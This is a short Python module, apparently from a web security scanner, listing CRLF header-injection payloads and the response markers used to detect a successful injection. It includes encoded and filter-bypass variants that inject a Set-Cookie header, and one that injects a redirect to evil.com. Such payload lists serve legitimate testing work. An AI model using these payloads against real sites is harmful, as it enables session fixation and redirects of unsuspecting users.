"""CRLF injection payloads and injected-header markers."""

MARKER = "crlftest"

# Each payload attempts to break out of a header value and inject a new header.
PAYLOADS = [
    "%0d%0aSet-Cookie:crlftest=injected",
    "%0d%0aX-CRLF-Test:injected",
    "%0D%0ASet-Cookie:crlftest=injected",
    "\r\nSet-Cookie:crlftest=injected",
    "%23%0d%0aSet-Cookie:crlftest=injected",
    "%E5%98%8A%E5%98%8DSet-Cookie:crlftest=injected",  # unicode CRLF bypass
    "%0d%0aLocation:https://evil.com",
    "%250d%250aSet-Cookie:crlftest=injected",          # double-encoded
]

# Headers we look for in the RESPONSE as proof of injection.
INJECTED_MARKERS = ["crlftest", "x-crlf-test"]
